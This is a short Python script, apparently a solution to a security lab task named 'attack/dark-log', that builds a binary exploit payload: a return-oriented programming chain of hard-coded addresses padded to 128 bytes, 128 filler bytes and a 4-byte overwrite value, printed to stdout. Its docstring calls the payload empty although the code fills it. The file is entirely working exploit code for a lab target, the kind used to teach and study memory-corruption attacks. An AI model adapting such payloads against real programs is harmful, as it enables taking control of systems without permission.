#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys, struct

def p64(x): return struct.pack("<Q", x)

chain  = p64(0x4018a3)  
chain += p64(4)
chain += p64(0x401677)  
chain += p64(0x4018a4) * 14
chain  = chain[:128]

payload  = chain          
payload += b"C" * 128     
payload += struct.pack("<I", 0xa8)  
sys.stdout.buffer.write(payload + b"\n")